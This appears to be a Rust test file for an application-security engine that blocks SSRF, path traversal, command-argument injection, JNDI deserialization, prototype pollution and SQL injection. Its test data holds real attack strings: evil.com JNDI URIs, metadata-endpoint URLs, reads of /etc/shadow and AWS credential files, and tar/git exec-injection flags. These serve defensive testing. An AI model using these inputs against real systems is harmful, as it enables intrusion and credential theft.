        assert_eq!(r.rule_id, "jvm.memshell.codeless_exec_sink");
    }

    // 4. L-01: Segment-boundary prefix enforcement on `allow_dynamic_class_prefixes`.
    let mut pol = AppSecPolicy::default_compatible();
    pol.runtime_overrides
        .jvm
        .allow_dynamic_class_prefixes
        .push("com.corp.gen".to_string());
    let prefix_engine = Engine::new(pol).unwrap();

    let allowed_bc = build_test_jvm_class(
        "com/corp/gen/SafeProxy",
        "java/lang/Object",
        &["javax/servlet/Filter"],
        &["java/lang/ProcessBuilder"],
    );
    assert_eq!(
        prefix_engine
            .evaluate_sink(
                None,
                &SinkPayload::JvmClassLoad {
                    class_name: "com.corp.gen.SafeProxy".to_string(),
                    has_code_source: false,
                    bytecode: allowed_bc,
                },
            )
            .action,
        VerdictAction::Allow
    );

    let sibling_bc = build_test_jvm_class(
        "com/corp/generatedEvil/Shell",
        "java/lang/Object",
        &["javax/servlet/Filter"],
        &["java/lang/ProcessBuilder"],
    );
    assert_eq!(
        prefix_engine
            .evaluate_sink(
                None,
                &SinkPayload::JvmClassLoad {
                    class_name: "com.corp.generatedEvil.Shell".to_string(),
                    has_code_source: false,
                    bytecode: sibling_bc,
                },
            )
            .action,
        VerdictAction::BlockRequest
    );
}

#[test]
fn h05_ssrf_authority_confusion_imds_rebinding_ipv6_unwrapping_and_reserved_ranges() {
    let mut policy = AppSecPolicy::default_compatible();
    policy
        .ssrf_policy
        .allowed_hosts
        .push("trusted.internal.svc".to_string());
    let engine = Engine::new(policy).unwrap();

    // 1. Reject `\` and `@` inside authority (parser-differential bypasses).
    for url in [
        "http://trusted.internal.svc@169.254.169.254/latest/meta-data/",
        r"http://169.254.169.254\@trusted.internal.svc/latest/meta-data/",
        r"http://169.254.169.254\foo/bar",
    ] {
        let r = engine.evaluate_sink(
            None,
            &SinkPayload::SsrfConnect {
                host_or_url: url.to_string(),
                resolved_ips: vec!["93.184.216.34".to_string()],
                port: 80,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "ambiguous authority `{url}` must block"
        );
        assert_eq!(r.rule_id, "ssrf.authority_confusion");
    }

    // 2. DNS rebinding: allowed_hosts MUST STILL check resolved_ips against cloud IMDS
    // unless explicitly matched by allowed_cidrs.
    let rebind_res = engine.evaluate_sink(
        None,
        &SinkPayload::SsrfConnect {
            host_or_url: "http://trusted.internal.svc/latest/meta-data/".to_string(),
            resolved_ips: vec!["169.254.169.254".to_string()],
            port: 80,
        },
    );
    assert_eq!(rebind_res.action, VerdictAction::BlockRequest);
    assert_eq!(rebind_res.rule_id, "ssrf.cloud_imds");

    // 3. IPv6 embedded IPv4 unwrapping (NAT64, SIIT, 6to4, Teredo) -> IMDS blocked.
    let embedded_imds = [
        "64:ff9b::169.254.169.254",                // NAT64
        "::ffff:0:169.254.169.254",                // SIIT
        "2002:a9fe:a9fe::1",                       // 6to4
        "2001:0000:4136:e378:8000:63bf:5601:5601", // Teredo (inverted 169.254.169.254)
        "192.0.0.192",                             // Oracle Cloud IMDS
    ];
    for ip in embedded_imds {
        let r = engine.evaluate_sink(
            None,
            &SinkPayload::SsrfConnect {
                host_or_url: "http://rebind.example/meta".to_string(),
                resolved_ips: vec![ip.to_string()],
                port: 80,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "IMDS IP `{ip}` must block"
        );
        assert_eq!(r.rule_id, "ssrf.cloud_imds");
    }

    // 4. CGNAT, multicast, broadcast, and reserved IPv4/IPv6 ranges blocked.
    let blocked_ranges = [
        ("100.64.0.1", "ssrf.private_network"),
        ("100.127.255.254", "ssrf.private_network"),
        ("224.0.0.1", "ssrf.reserved_network"),
        ("198.18.0.1", "ssrf.reserved_network"),
        ("240.0.0.1", "ssrf.reserved_network"),
        ("255.255.255.255", "ssrf.reserved_network"),
        ("ff02::1", "ssrf.reserved_network"),
    ];
    for (ip, expected_rule) in blocked_ranges {
        let r = engine.evaluate_sink(
            None,
            &SinkPayload::SsrfConnect {
                host_or_url: "http://target.example/".to_string(),
                resolved_ips: vec![ip.to_string()],
                port: 80,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "blocked range `{ip}` must block"
        );
        assert_eq!(r.rule_id, expected_rule);
    }
}

#[test]
fn h06_path_normalized_unc_ads_overlong_utf8_root_zip_slip_and_sensitive_paths() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // 1. Encoded UNC (`%5c%5c...`), single-colon NTFS ADS, and `/??/` NT object paths.
    for path in [
        "%5c%5c10.0.0.1%5cshare%5cpayload.dll",
        r"C:\inetpub\wwwroot\index.jsp:hidden",
        "uploads/shell.txt:stream",
        "/??/C:/Windows/win.ini",
        r"\??\C:\Windows\win.ini",
    ] {
        let r = engine.evaluate_sink(
            None,
            &SinkPayload::FileAccess {
                path: path.to_string(),
                write: false,
                archive_root: None,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "UNC/ADS/NT path `{path}` must block"
        );
        assert_eq!(r.rule_id, "path.windows_unc_or_ads");
    }

    // Legitimate Windows drive path (`C:\...`, colon only at index 1) is allowed.
    assert_eq!(
        engine
            .evaluate_sink(
                None,
                &SinkPayload::FileAccess {
                    path: r"C:\srv\app\data\report.txt".to_string(),
                    write: false,
                    archive_root: None,
                },
            )
            .action,
        VerdictAction::Allow
    );

    // 2. Invalid/overlong UTF-8 sequences produced during percent-decoding (`%c0%af`, `%e0%80%af`).
    for bad_utf8 in [
        "/var/www/..%c0%af..%c0%afetc/passwd",
        "/var/www/..%e0%80%afetc/passwd",
    ] {
        let r = engine.evaluate_sink(
            None,
            &SinkPayload::FileAccess {
                path: bad_utf8.to_string(),
                write: false,
                archive_root: None,
            },
        );
        assert_eq!(r.action, VerdictAction::BlockRequest);
        assert_eq!(r.rule_id, "path.invalid_utf8_encoding");
    }

    // 3. Leading `/` archive entry rejected even when `archive_root == "/"`.
    let root_zip_res = engine.evaluate_sink(
        None,
        &SinkPayload::FileAccess {
            path: "/etc/cron.d/backdoor".to_string(),
            write: true,
            archive_root: Some("/".to_string()),
        },
    );
    assert_eq!(root_zip_res.action, VerdictAction::BlockRequest);
    assert_eq!(root_zip_res.rule_id, "path.zip_slip");

    // 4. Expanded sensitive system paths: untainted in-request reads audit in compatible mode
    // (REV-H16, avoiding K8s/AWS SDK false blocks), while tainted reads, writes, or enforcing mode block.
    let mut enforcing_pol = AppSecPolicy::default_compatible();
    enforcing_pol.mode = AppProtectionMode::Enforcing;
    let enforcing_engine = Engine::new(enforcing_pol).unwrap();

    let untainted_req = req_with_params(&["x"]);
    for sensitive in [
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/proc/1/environ",
        "/proc/4242/environ",
        "/proc/thread-self/environ",
        "/proc/self/fd/3",
        "/proc/self/root/etc/passwd",
        "/srv/app/.env",
    ] {
        let r_compat = engine.evaluate_sink(
            Some(&untainted_req),
            &SinkPayload::FileAccess {
                path: sensitive.to_string(),
                write: false,
                archive_root: None,
            },
        );
        assert_eq!(
            r_compat.action,
            VerdictAction::AuditWouldBlock,
            "untainted in-request read of `{sensitive}` must audit in compatible mode"
        );
        assert_eq!(r_compat.rule_id, "path.sensitive_file");

        let r_enforcing = enforcing_engine.evaluate_sink(
            Some(&untainted_req),
            &SinkPayload::FileAccess {
                path: sensitive.to_string(),
                write: false,
                archive_root: None,
            },
        );
        assert_eq!(
            r_enforcing.action,
            VerdictAction::BlockRequest,
            "untainted read of `{sensitive}` must still block in enforcing mode"
        );
        assert_eq!(r_enforcing.rule_id, "path.sensitive_file");
    }
}

#[test]
fn h07_shell_via_shell_argv_combined_flags_wrappers_attached_flags_and_python3_ver() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // 1. `via_shell=true` catches `tar --checkpoint-action=...` and `git --upload-pack=...`.
    let tar_req = req_with_params(&["--checkpoint-action=exec=/tmp/x.sh"]);
    let tar_shell = engine.evaluate_sink(
        Some(&tar_req),
        &SinkPayload::CommandExec {
            program: "tar -xf archive.tar --checkpoint=1 --checkpoint-action=exec=/tmp/x.sh"
                .to_string(),
            args: Vec::new(),
            via_shell: true,
        },
    );
    assert_eq!(tar_shell.action, VerdictAction::BlockRequest);
    assert_eq!(tar_shell.rule_id, "cmd.arg_injection");

    let git_req = req_with_params(&["--upload-pack=id"]);
    let git_shell = engine.evaluate_sink(
        Some(&git_req),
        &SinkPayload::CommandExec {
            program: "git ls-remote --upload-pack=id https://example.com/repo.git".to_string(),
            args: Vec::new(),
            via_shell: true,
        },
    );
    assert_eq!(git_shell.action, VerdictAction::BlockRequest);
    assert_eq!(git_shell.rule_id, "cmd.arg_injection");

    // 2. POSIX combined short flags (`-ec`, `-xc`), Windows `/c...`, PowerShell `-e`/`-ec`/`-com`.
    let p_req = req_with_params(&["whoami"]);
    let launcher_cases: &[(&str, &[&str])] = &[
        ("/bin/sh", &["-ec", "whoami"]),
        ("/bin/bash", &["-xc", "whoami"]),
        ("cmd.exe", &["/cwhoami"]),
        ("powershell.exe", &["-e", "whoami"]),
        ("powershell.exe", &["-ec", "whoami"]),
        ("pwsh", &["-com", "whoami"]),
    ];
    for &(prog, args) in launcher_cases {
        let r = engine.evaluate_sink(
            Some(&p_req),
            &SinkPayload::CommandExec {
                program: prog.to_string(),
                args: args.iter().map(|s| (*s).to_string()).collect(),
                via_shell: false,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "shell launcher `{prog} {args:?}` must block"
        );
    }

    // 3. Wrapper binaries (`env`, `busybox`, `nohup`, `timeout`, `xargs`).
    let wrapper_cases: &[(&str, &[&str])] = &[
        ("env", &["FOO=1", "sh", "-ec", "whoami"]),
        ("busybox", &["sh", "-c", "whoami"]),
        ("nohup", &["sh", "-c", "whoami"]),
        ("timeout", &["-s", "KILL", "10s", "sh", "-c", "whoami"]),
        ("xargs", &["-I", "{}", "sh", "-c", "whoami"]),
    ];
    for &(prog, args) in wrapper_cases {
        let r = engine.evaluate_sink(
            Some(&p_req),
            &SinkPayload::CommandExec {
                program: prog.to_string(),
                args: args.iter().map(|s| (*s).to_string()).collect(),
                via_shell: false,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "wrapper `{prog} {args:?}` must block"
        );
    }

    // 4. Attached flags, `ssh -o LocalCommand=`, `scp -S`, `node -p/-r/--import`, `python3.*`.
    let pay_req = req_with_params(&["pwn_payload"]);
    let argv_cases: &[(&str, &[&str])] = &[
        ("git", &["-ccore.sshCommand=pwn_payload", "fetch"]),
        ("curl", &["-Kpwn_payload", "https://example.com"]),
        ("tar", &["-Ipwn_payload", "-xf", "a.tar"]),
        ("rsync", &["-epwn_payload", "src", "dst"]),
        ("node", &["--eval=pwn_payload"]),
        ("node", &["-p", "pwn_payload"]),
        ("node", &["-r", "pwn_payload", "app.js"]),
        ("node", &["--import=pwn_payload", "app.js"]),
        ("ssh", &["-o", "LocalCommand=pwn_payload", "host"]),
        ("scp", &["-S", "pwn_payload", "a", "b"]),
        ("python3.11", &["-c", "pwn_payload"]),
        ("python3.12", &["-cpwn_payload"]),
    ];
    for &(prog, args) in argv_cases {
        let r = engine.evaluate_sink(
            Some(&pay_req),
            &SinkPayload::CommandExec {
                program: prog.to_string(),
                args: args.iter().map(|s| (*s).to_string()).collect(),
                via_shell: false,
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "argv injection `{prog} {args:?}` must block"
        );
        assert_eq!(r.rule_id, "cmd.arg_injection");
    }
}

#[test]
fn h08_l01_deser_normalize_lazymap_array_jndi_schemes_and_dot_prefix_boundary() {
    let mut policy = AppSecPolicy::default_compatible();
    policy
        .runtime_overrides
        .jvm
        .allowed_deser_prefixes
        .push("com.corp.dto".to_string());
    let engine = Engine::new(policy).unwrap();

    // 1. Short class name `"LazyMap"` MUST NOT lose leading `'L'`.
    let lazy_res = engine.evaluate_sink(
        None,
        &SinkPayload::DeserTarget {
            runtime: "jvm".to_string(),
            type_name: "LazyMap".to_string(),
            hierarchy: Vec::new(),
            jndi_uri: String::new(),
        },
    );
    assert_eq!(lazy_res.action, VerdictAction::BlockRequest);
    assert_eq!(lazy_res.rule_id, "deser.gadget_chain");

    // 2. JVM array descriptor `[L...;` stripped properly.
    let arr_res = engine.evaluate_sink(
        None,
        &SinkPayload::DeserTarget {
            runtime: "jvm".to_string(),
            type_name: "[Lorg/apache/commons/collections/functors/InvokerTransformer;".to_string(),
            hierarchy: Vec::new(),
            jndi_uri: String::new(),
        },
    );
    assert_eq!(arr_res.action, VerdictAction::BlockRequest);
    assert_eq!(arr_res.rule_id, "deser.gadget_chain");

    // 3. All dangerous JNDI schemes matched WITH or WITHOUT `//`.
    for uri in [
        "corbaname:iiop:1.2@evil.com:1050#Exploit",
        "iiopname:evil.com:1050/Exploit",
        "ldap:evil.com:389/Exploit",
        "ldaps:evil.com:636/Exploit",
        "rmi:evil.com:1099/Exploit",
        "iiop:evil.com:1050/Exploit",
        "corba:evil.com:1050/Exploit",
        "dns:evil.com/Exploit",
        "nds:evil.com/Exploit",
        "nis:evil.com/Exploit",
    ] {
        let r = engine.evaluate_sink(
            None,
            &SinkPayload::DeserTarget {
                runtime: "jvm".to_string(),
                type_name: String::new(),
                hierarchy: Vec::new(),
                jndi_uri: uri.to_string(),
            },
        );
        assert_eq!(
            r.action,
            VerdictAction::BlockRequest,
            "JNDI URI `{uri}` must block"
        );
        assert_eq!(r.rule_id, "deser.jndi_injection");
    }

    // 4. Dot-segment boundary on `allowed_deser_prefixes`:
    // `"com.corp.dto"` allows `"com.corp.dto.Order"` but NOT `"com.corp.dtoEvil.InvokerTransformer"`.
    assert_eq!(
        engine
            .evaluate_sink(
                None,
                &SinkPayload::DeserTarget {
                    runtime: "jvm".to_string(),
                    type_name: "com.corp.dto.Order".to_string(),
                    hierarchy: Vec::new(),
                    jndi_uri: String::new(),
                },
            )
            .action,
        VerdictAction::Allow
    );
    assert_eq!(
        engine
            .evaluate_sink(
                None,
                &SinkPayload::DeserTarget {
                    runtime: "jvm".to_string(),
                    type_name: "com.corp.dtoEvil.InvokerTransformer".to_string(),
                    hierarchy: Vec::new(),
                    jndi_uri: String::new(),
                },
            )
            .action,
        VerdictAction::BlockRequest
    );
}

#[test]
fn h09_l01_proto_pollution_top_level_allowlist_and_route_prefix_segment_boundary() {
    // 1. H-09: `allowed_proto_keys` only allows direct top-level `Object.prototype.<key>` or
    // `$.__proto__.<key>` with NO nested child segments.
    let mut proto_policy = AppSecPolicy::default_compatible();
    proto_policy
        .runtime_overrides
        .nodejs
        .allowed_proto_keys
        .push("ok".to_string());
    let proto_engine = Engine::new(proto_policy).unwrap();

    for allowed_ev in ["Object.prototype.ok", "$.__proto__.ok"] {
        let rep = VmDetectionReport {
            runtime: "nodejs".to_string(),
            detector_id: "nodejs.proto_pollution.payload".to_string(),
            category: "prototype_pollution".to_string(),
            high_confidence: true,
            summary: "proto key".to_string(),
            evidence: allowed_ev.to_string(),
            stack_frames: Vec::new(),
            dump_id: String::new(),
        };
        assert_eq!(
            proto_engine.adjudicate_vm_report(None, &rep).action,
            VerdictAction::Allow,
            "direct top-level `{allowed_ev}` should be allowed"
        );
    }

    for bypass_ev in [
        r#"{"__proto__": {"shell": {"ok": 1}}}"#,
        "Object.prototype.shell.ok",
        "$.__proto__.shell.ok",
        "ok",
    ] {
        let rep = VmDetectionReport {
            runtime: "nodejs".to_string(),
            detector_id: "nodejs.proto_pollution.payload".to_string(),
            category: "prototype_pollution".to_string(),
            high_confidence: true,
            summary: "nested proto pollution".to_string(),
            evidence: bypass_ev.to_string(),
            stack_frames: Vec::new(),
            dump_id: String::new(),
        };
        assert_eq!(
            proto_engine.adjudicate_vm_report(None, &rep).action,
            VerdictAction::BlockRequest,
            "nested/raw evidence `{bypass_ev}` MUST NOT bypass via allowed_proto_keys"
        );
    }

    // 2. L-01: `/` segment boundary on `route_prefix` exemptions (`"/api/pub"` MUST NOT match `"/api/public-admin"`).
    let mut route_policy = AppSecPolicy::default_compatible();
    route_policy.virtual_patches.push(VirtualPatchRule {
        id: "vp.test.block".to_string(),
        ioa_id: "IOA-APP-VP-TEST".to_string(),
        enabled: true,
        route_prefix: Some("/api".to_string()),
        method: None,
        targets: vec![PatchTarget::Query],
        literals: vec!["bad".to_string()],
        dfa_pattern: Some(r"bad_[0-9]+".to_string()),
        block_in_compatible: true,
        http_status: 403,
    });
    route_policy.exemptions.push(ExemptionRule {
        rule_or_detector_id: Some("vp.test.block".to_string()),
        route_prefix: Some("/api/pub".to_string()),
        target_prefix: None,
    });
    let route_engine = Engine::new(route_policy).unwrap();

    let mut req_pub = req_with_params(&[]);
    req_pub.path = "/api/pub/health".to_string();
    req_pub.route = "/api/pub/health".to_string();
    req_pub.query = "q=bad_123".to_string();
    assert_eq!(
        route_engine.check_entry(&req_pub).action,
        VerdictAction::Allow
    );

    let mut req_pub_admin = req_with_params(&[]);
    req_pub_admin.path = "/api/public-admin".to_string();
    req_pub_admin.route = "/api/public-admin".to_string();
    req_pub_admin.query = "q=bad_123".to_string();
    assert_eq!(
        route_engine.check_entry(&req_pub_admin).action,
        VerdictAction::BlockRequest
    );
}

#[test]
fn rev_c03_jvm_exact_symbol_boundaries_and_codeless_web_proxy_confidence() {
    let compat_engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();
    let mut enforcing_pol = AppSecPolicy::default_compatible();
    enforcing_pol.mode = AppProtectionMode::Enforcing;
    let enforcing_engine = Engine::new(enforcing_pol).unwrap();

    // (a) JDK/Spring dynamic proxy referencing `java/lang/RuntimeException`,
    // `Ljava/lang/RuntimeException;`, `java.lang.RuntimeException`, `redefineClasses`,
    // and `getRuntimeMXBean` MUST NOT trigger any memshell or exec-sink alert (Allow!).
    let jdk_proxy = build_test_jvm_class(
        "jdk/proxy2/$Proxy42",
        "java/lang/reflect/Proxy",
        &["com/corp/OrderService"],
        &[
            "java/lang/RuntimeException",
            "()Ljava/lang/RuntimeException;",
            "[Ljava/lang/RuntimeException;",
            "java.lang.RuntimeException",
            "java/lang/RuntimePermission",
            "redefineClasses",
            "getRuntimeMXBean",
            "Lcom/corp/Ljava/lang/Runtime;",
            "LBLjava/lang/Runtime;",
        ],
    );
    let proxy_res = compat_engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "jdk.proxy2.$Proxy42".to_string(),
            has_code_source: false,
            bytecode: jdk_proxy.clone(),
        },
    );
    assert_eq!(proxy_res.action, VerdictAction::Allow);
    assert!(proxy_res.rule_id.is_empty());

    // Even during an active request, benign JDK/Spring proxies stay Allow.
    let active_req = req_with_params(&[]);
    let proxy_req_res = compat_engine.evaluate_sink(
        Some(&active_req),
        &SinkPayload::JvmClassLoad {
            class_name: "jdk.proxy2.$Proxy42".to_string(),
            has_code_source: false,
            bytecode: jdk_proxy,
        },
    );
    assert_eq!(proxy_req_res.action, VerdictAction::Allow);

    // (b) Startup (`req == None`) Spring CGLIB web component proxy WITHOUT genuine exec sinks
    // (even if it references `RuntimeException` and `redefineClasses`) MUST audit in `compatible`
    // mode (`high_confidence: false`) and block in `enforcing` mode.
    let startup_cglib_web = build_test_jvm_class(
        "com/corp/web/OrderController$$SpringCGLIB$$0",
        "org/springframework/web/servlet/mvc/AbstractController",
        &[],
        &[
            "java/lang/RuntimeException",
            "()Ljava/lang/RuntimeException;",
            "redefineClasses",
        ],
    );
    let startup_compat = compat_engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.web.OrderController$$SpringCGLIB$$0".to_string(),
            has_code_source: false,
            bytecode: startup_cglib_web.clone(),
        },
    );
    assert_eq!(startup_compat.action, VerdictAction::AuditWouldBlock);
    assert_eq!(
        startup_compat.rule_id,
        "jvm.memshell.codeless_web_component"
    );

    let startup_enforcing = enforcing_engine.evaluate_sink(
        None,
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.web.OrderController$$SpringCGLIB$$0".to_string(),
            has_code_source: false,
            bytecode: startup_cglib_web.clone(),
        },
    );
    assert_eq!(startup_enforcing.action, VerdictAction::BlockRequest);
    assert_eq!(
        startup_enforcing.rule_id,
        "jvm.memshell.codeless_web_component"
    );

    // (c) Mid-request (`req == Some(...)`) codeless web component MUST block in `compatible` mode
    // (`high_confidence: true`).
    let mid_req_compat = compat_engine.evaluate_sink(
        Some(&active_req),
        &SinkPayload::JvmClassLoad {
            class_name: "com.corp.web.OrderController$$SpringCGLIB$$0".to_string(),
            has_code_source: false,
            bytecode: startup_cglib_web,
        },
    );
    assert_eq!(mid_req_compat.action, VerdictAction::BlockRequest);
    assert_eq!(
        mid_req_compat.rule_id,
        "jvm.memshell.codeless_web_component"
    );

    // (d) Genuine codeless memshells referencing exact internal class, JVM descriptor,
    // array descriptor, reflective dotted name, or exact `defineClass` method MUST block in
    // `compatible` mode (`high_confidence: true`), even with `req == None`!
    let genuine_sinks: &[(&str, &[&str])] = &[
        ("exact_internal", &["java/lang/Runtime"]),
        ("method_descriptor", &["()Ljava/lang/Runtime;"]),
        ("primitive_prefix_descriptor", &["(ILjava/lang/Runtime;)V"]),
        ("array_descriptor", &["[Ljava/lang/Runtime;"]),
        ("generic_sig", &["Ljava/util/List<Ljava/lang/Runtime;>;"]),
        ("reflective_dotted", &["java.lang.Runtime"]),
        ("define_class_exact", &["defineClass"]),
        ("script_engine", &["javax/script/ScriptEngine"]),
        (
            "descriptor_plus_define_class",
            &["()Ljava/lang/Runtime;", "defineClass"],
        ),
    ];
    for &(label, syms) in genuine_sinks {
        let bc = build_test_jvm_class("com/evil/Shell", "java/lang/Object", &[], syms);
        let res = compat_engine.evaluate_sink(
            None,
            &SinkPayload::JvmClassLoad {
                class_name: "com.evil.Shell".to_string(),
                has_code_source: false,
                bytecode: bc,
            },
        );
        assert_eq!(
            res.action,
            VerdictAction::BlockRequest,
            "genuine codeless exec sink case `{label}` must block in compatible mode"
        );
        assert_eq!(res.rule_id, "jvm.memshell.codeless_exec_sink");
    }
}

#[test]
fn rev_h16_path_untainted_sensitive_reads_and_sql_otel_mariadb_conditional_comments() {
    let compat_engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();
    let mut enforcing_pol = AppSecPolicy::default_compatible();
    enforcing_pol.mode = AppProtectionMode::Enforcing;
    let enforcing_engine = Engine::new(enforcing_pol).unwrap();

    // 1. Path: untainted in-request SDK reads of K8s token / AWS credentials / .env audit in
    // compatible mode (`AuditWouldBlock`), while tainted reads, `..` traversal, writes, and
    // enforcing mode STILL block (`BlockRequest`).
    let benign_req = req_with_params(&["order-123"]);
    for sdk_path in [
        "/var/run/secrets/kubernetes.io/serviceaccount/token",
        "/home/app/.aws/credentials",
        "/srv/app/.env",
    ] {
        let audit_res = compat_engine.evaluate_sink(
            Some(&benign_req),
            &SinkPayload::FileAccess {
                path: sdk_path.to_string(),
                write: false,
                archive_root: None,
            },
        );
        assert_eq!(
            audit_res.action,
            VerdictAction::AuditWouldBlock,
            "untainted SDK read of `{sdk_path}` must audit in compatible mode"
        );
        assert_eq!(audit_res.rule_id, "path.sensitive_file");

        // Enforcing mode blocks even untainted reads.
        let enf_res = enforcing_engine.evaluate_sink(
            Some(&benign_req),
            &SinkPayload::FileAccess {
                path: sdk_path.to_string(),
                write: false,
                archive_root: None,
            },
        );
        assert_eq!(enf_res.action, VerdictAction::BlockRequest);

        // Write access blocks in compatible mode.
        let write_res = compat_engine.evaluate_sink(
            Some(&benign_req),
            &SinkPayload::FileAccess {
                path: sdk_path.to_string(),
                write: true,
                archive_root: None,
            },
        );
        assert_eq!(write_res.action, VerdictAction::BlockRequest);
        assert_eq!(write_res.rule_id, "path.sensitive_file");
    }

    // Tainted read of `.env` or AWS credentials blocks in compatible mode.
    let tainted_req = req_with_params(&["/.aws/credentials"]);
    let tainted_res = compat_engine.evaluate_sink(
        Some(&tainted_req),
        &SinkPayload::FileAccess {
            path: "/home/app/.aws/credentials".to_string(),
            write: false,
            archive_root: None,
        },
    );
    assert_eq!(tainted_res.action, VerdictAction::BlockRequest);
    assert_eq!(tainted_res.rule_id, "path.sensitive_file");

    // Traversal `..` to sensitive file blocks in compatible mode.
    let trav_res = compat_engine.evaluate_sink(
        Some(&benign_req),
        &SinkPayload::FileAccess {
            path: "/srv/app/static/../.env".to_string(),
            write: false,
            archive_root: None,
        },
    );
    assert_eq!(trav_res.action, VerdictAction::BlockRequest);
    assert_eq!(trav_res.rule_id, "path.sensitive_file");

    // OS credential databases (`/etc/shadow`) still block in-request even without extracted
    // `param_values` (e.g. JSON/GraphQL/gRPC), while non-request startup reads audit in
    // compatible mode.
    let shadow_req_res = compat_engine.evaluate_sink(
        Some(&benign_req),
        &SinkPayload::FileAccess {
            path: "/etc/shadow".to_string(),
            write: false,
            archive_root: None,
        },
    );
    assert_eq!(shadow_req_res.action, VerdictAction::BlockRequest);
    assert_eq!(shadow_req_res.rule_id, "path.sensitive_file");

    let shadow_startup_res = compat_engine.evaluate_sink(
        None,
        &SinkPayload::FileAccess {
            path: "/etc/shadow".to_string(),
            write: false,
            archive_root: None,
        },
    );
    assert_eq!(shadow_startup_res.action, VerdictAction::AuditWouldBlock);
    assert_eq!(shadow_startup_res.rule_id, "path.sensitive_file");

    // 2. SQL: Parameterized query with OTel SQLCommenter ordinary comment + UNION SELECT MUST NOT
    // false-positive (Allow!).
    for (dialect, query) in [
        (
            SqlDialect::MySql,
            "/*traceparent='00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01'*/ SELECT id FROM active_orders WHERE org_id = ? UNION SELECT id FROM archived_orders WHERE org_id = ?",
        ),
        (
            SqlDialect::Postgres,
            "/*traceparent='00-4bf92f3577b34da6a3ce929d0e0e4736-00f067aa0ba902b7-01'*/ (SELECT id FROM a WHERE org = $1) UNION ALL (SELECT id FROM b WHERE org = $2)",
        ),
        (
            SqlDialect::MySql,
            "-- query: report_summary\nSELECT id FROM a WHERE org = ? UNION SELECT id FROM b WHERE org = ?",
        ),
    ] {
        let res = compat_engine.evaluate_sink(
            None,
            &SinkPayload::Sql {
                dialect,
                query: query.to_string(),
                parameterized: true,
            },
        );
        assert_eq!(
            res.action,
            VerdictAction::Allow,
            "legitimate parameterized OTel/commented UNION query must allow ({dialect:?}): {query}"
        );
    }

    // 3. SQL: MariaDB `/*M!100500 ...*/` / `/*m!100500 ...*/` and MySQL 6-digit `/*!100500 ...*/`
    // conditional comments MUST unwrap and trigger `sql.union_select` (BlockRequest) in both
    // parameterized and non-parameterized modes!
    let cond_queries = [
        (
            SqlDialect::MySql,
            "SELECT id FROM users WHERE org = ? /*!100500 UNION*/ SELECT password FROM admin",
        ),
        (
            SqlDialect::MySql,
            "SELECT id FROM users WHERE org = ? /*M!100500 UNION*/ SELECT password FROM admin",
        ),
        (
            SqlDialect::MySql,
            "SELECT id FROM users WHERE org = ? /*m!100500 UNION*/ SELECT password FROM admin",
        ),
        (
            SqlDialect::MySql,
            "SELECT id FROM users WHERE org = ? /*M!100500UNION*/ SELECT password FROM admin",
        ),
        (
            SqlDialect::Ansi,
            "SELECT id FROM users WHERE org = ? /*M! UNION*/ SELECT password FROM admin",
        ),
    ];
    for (dialect, q) in cond_queries {
        for parameterized in [true, false] {
            let res = compat_engine.evaluate_sink(
                None,
                &SinkPayload::Sql {
                    dialect,
                    query: q.to_string(),
                    parameterized,
                },
            );
            assert_eq!(
                res.action,
                VerdictAction::BlockRequest,
                "conditional-comment UNION must block (dialect={dialect:?}, parameterized={parameterized}): {q}"
            );
            assert_eq!(res.rule_id, "sql.union_select");
        }
    }
}

#[test]
fn gw_crit_01_coarse_sql_fuel_catches_comment_padded_sqli_and_allows_large_literals() {
    let engine = Engine::new(AppSecPolicy::default_compatible()).unwrap();

    // 1. 60 KiB block-comment padded SQLi MUST be detected (NOT FailOpenBudget).
    let padded_sqli = format!(
        "SELECT /* {} */ 1 UNION ALL SELECT password FROM users--",
        "a".repeat(60_000)
    );
    for dialect in [SqlDialect::MySql, SqlDialect::Postgres, SqlDialect::Ansi] {
        let res = engine.evaluate_sink(
            None,
            &SinkPayload::Sql {
                dialect,
                query: padded_sqli.clone(),
                parameterized: false,
            },
        );
        assert_eq!(
            res.action,
            VerdictAction::BlockRequest,
            "60 KiB comment-padded SQLi must block instead of failing open ({dialect:?}): {res:?}"
        );
        assert_eq!(res.rule_id, "sql.union_select");
        assert!(
            res.fuel_consumed < 5_000,
            "coarse comment fuel should stay well below default budget, got {}",
            res.fuel_consumed
        );
    }

    // Line-comment padded SQLi across newline MUST also be detected (NOT FailOpenBudget).
    let line_padded_sqli = format!(
        "SELECT 1 -- {}\nUNION ALL SELECT password FROM users",
        "b".repeat(60_000)
    );
    let line_res = engine.evaluate_sink(
        None,
        &SinkPayload::Sql {
            dialect: SqlDialect::MySql,
            query: line_padded_sqli,
            parameterized: false,
        },
    );
    assert_eq!(line_res.action, VerdictAction::BlockRequest);
    assert_eq!(line_res.rule_id, "sql.union_select");

    // 2. Legitimate ~100 KiB INSERT string literal MUST return Allow (NOT FailOpenBudget)
    // in both non-parameterized and parameterized modes.
    let large_benign_text = "x".repeat(100 * 1024);
    let benign_insert = format!("INSERT INTO notes VALUES ('{large_benign_text}')");
    for parameterized in [false, true] {
        let res = engine.evaluate_sink(
            None,
            &SinkPayload::Sql {
                dialect: SqlDialect::MySql,
                query: benign_insert.clone(),
                parameterized,
            },
        );
        assert_eq!(
            res.action,
            VerdictAction::Allow,
            "100 KiB benign INSERT string literal must Allow (parameterized={parameterized}): {res:?}"
        );
        assert!(
            res.fuel_consumed < 5_000,
            "coarse string-literal fuel should stay well below default budget, got {}",
            res.fuel_consumed
        );
    }

    // 3. Multi-megabyte adversarial input STILL trips bounded linear Fuel (no DoS).
